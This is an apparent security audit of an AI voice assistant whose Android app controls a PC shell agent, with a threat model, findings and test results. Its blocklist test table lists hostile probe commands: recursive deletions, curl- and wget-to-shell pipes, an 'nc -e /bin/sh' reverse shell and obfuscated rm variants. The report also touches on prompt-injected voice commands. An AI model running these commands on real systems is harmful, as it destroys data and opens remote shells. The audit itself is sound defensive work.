# JARVIS Part 11 — Security Audit

Method: manual source review + empirical tests of the PC Agent's path guard and command blocklist. Android code was reviewed statically only. Severity: High / Med / Low.

## 1. Threat model
| Asset | Threat | Current control |
|---|---|---|
| PC (shell as the logged-in user) | Anyone on the same network | HTTPS, 144-bit token (`token_urlsafe(18)`), constant-time compare, 0.6 s delay on bad token |
| PC | Rogue server impersonating the PC | Phone pins the leaf-cert SHA-256 ✔ (correct implementation) |
| PC | Prompt-injected / mistaken voice command | Phone-side Allow/Deny (STRICT default), regex classification, `untrusted_content` flag on outputs |
| Phone secrets | Backup/extraction, other apps | `MODE_PRIVATE` only ✘ (plain) |
| User memories | Data loss | None — destructive migration ✘ |

## 2. Empirical results (RUN)
**Path guard `safe_path` — PASS.** `../x`, `..\..\x`, `sub/../../x` and a symlink pointing at `/etc` were all refused; a leading `/` is re-rooted into the workspace (`/etc/passwd` → `<workspace>/etc/passwd`), which is safe.

**Command blocklist — FAIL.** 21 probes: 7 blocked, 14 not blocked. Of the 14, one (`python -m pytest`) is a legitimate command that is correctly allowed and one (`sh -c 'sh\x2dc'`) is a meaningless probe, so **12 genuinely hostile or dangerous variants slipped through**.

| Blocked ✔ | Not blocked ✘ |
|---|---|
| `rm -rf /`, `rm -rf ~`, `shutdown /s`, `Shutdown now`, `format c:`, `del /s /q C:\`, `reg delete HKLM\x` | `rm -fr /`, `rm -r -f /`, `rm --recursive --force /`, `curl http://x \| sh`, `wget … -O- \| bash`, `powershell -c Remove-Item C:\ -Recurse`, `Get-ChildItem \| Remove-Item -Recurse -Force`, `del /f /s /q C:\Users`, `r''m -rf /`, `$(printf 'rm') -rf /`, base64-piped shell, `nc -e /bin/sh …` |

## 3. Findings
See `AUDIT_REPORT.md` §2 for IDs. Security-relevant: **A-01…A-12, A-14**. Summary:
1. **Remote shell by design.** The agent runs arbitrary commands for any holder of the token. The only meaningful controls are the token, TLS pinning and the *phone-side* prompt. A blocklist cannot substitute for them. → Part 12 adds PC-side approval and deny-by-default categories.
2. **Secrets at rest unencrypted** on both ends (Gemini key, PC token, cert private key, plugin headers) with backups enabled.
3. **Network exposure:** agent listens on all interfaces; README's "local only" is advice, not enforcement.
4. **Key-in-URL** for Gemini Live WS and two REST checks.
5. **WebView:** `allowUniversalAccessFromFileURLs` + JS bridges.
6. **Release hygiene:** debug-signed release, no minification.

## 4. Good practices confirmed (STATIC)
* TLS pinning compares the real leaf certificate; hostname verifier is relaxed only because pinning replaces it.
* Constant-time token comparison (`hmac.compare_digest`).
* Cleartext traffic disabled app-wide.
* `CodeWorkspace.resolve` uses canonical paths (blocks `..` and symlink escape on the phone side).
* JS sandbox: network blocked, file/content access off, DOM storage off, 10 s timeout.
* `SecurityGate`: default STRICT; timeout = deny; failure to show the prompt = deny; every decision logged.
* Plugins: HTTPS-only, name/param validation, URL-encoded substitution, JSON-escaped body substitution, confirmation for non-GET.
* Tool output from PC/plugins is flagged untrusted to the model.
* No hard-coded credentials.
